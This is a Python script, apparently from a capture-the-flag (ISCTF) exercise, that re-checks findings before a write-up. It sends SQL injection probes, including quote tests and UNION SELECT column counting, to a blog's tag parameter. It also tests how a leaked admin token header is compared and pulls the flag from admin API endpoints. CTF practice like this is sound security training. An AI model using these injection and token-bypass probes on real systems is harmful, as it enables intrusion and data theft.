# -*- coding: utf-8 -*-
"""t99: 写 WP 前复核几个关键细节
   (1) 单引号到底是被剥掉还是原样进入 SQL
   (2) tag 页 UNION 的列数（6）
   (3) 头值比对规则（大小写不敏感 + trim）再确认一遍
   (4) admin/stats 是否真的无论如何都 403（需要 secret？）
"""
import re
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()
ERR = re.compile(r'(?:Fatal error|Uncaught|Warning).{0,300}', re.S)
ROW = re.compile(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', re.S)

def tag(payload):
    r = S.get(BASE + "/", params={"tag": payload}, headers=UA, timeout=20)
    e = ERR.search(r.text)
    rows = ROW.findall(r.text)
    return ("ERR:" + e.group(0)[:180].replace("\n", " ")) if e else ("OK:%d rows %r" % (len(rows), rows[:2]))

print("=== 1. 单引号处理 ===")
for p in ["php'", "php''", "php'-- -", "0x41'", "php\x27", "php%27"]:
    print("  %-14r -> %s" % (p, tag(p)))

print("\n=== 2. 列数 ===")
for n in (4, 5, 6, 7, 8):
    cols = ",".join(str(i) for i in range(1, n + 1))
    print("  %d cols -> %s" % (n, tag("and 1=2 union select %s-- -" % cols)))

print("\n=== 3. 头值比对规则 ===")
for v in ["adm_7f59bf", "ADM_7F59BF", " adm_7f59bf", "adm_7f59bf ", "adm_7f59bf\t",
          "\tadm_7f59bf", "AdM_7f59Bf", "adm_7f59bf\n"]:
    r = S.get(BASE + "/lp-json/lp/v2/admin/options", headers={**UA, "X-LP-Token": v}, timeout=20)
    print("  %-18r -> %d %s" % (v, r.status_code, "FLAG" if "ISCTF{" in r.text else "403"))

print("\n=== 4. admin/stats 是否需要 secret ===")
for q in ["", "?secret=1", "?secret=adm_7f59bf", "?secret=litepress"]:
    r = S.get(BASE + "/lp-json/lp/v2/admin/stats" + q, headers={**UA, "X-LP-Token": "adm_7f59bf"}, timeout=20)
    print("  stats%-22s -> %d %s" % (q, r.status_code, r.text[:110]))

print("\n=== 5. flag 响应原文（直接 curl 等价） ===")
r = S.get(BASE + "/lp-json/lp/v2/admin/options", headers={**UA, "X-LP-Token": "adm_7f59bf"}, timeout=20)
print("  status:", r.status_code)
print("  ctype :", r.headers.get("Content-Type"))
print("  body  :", r.text)
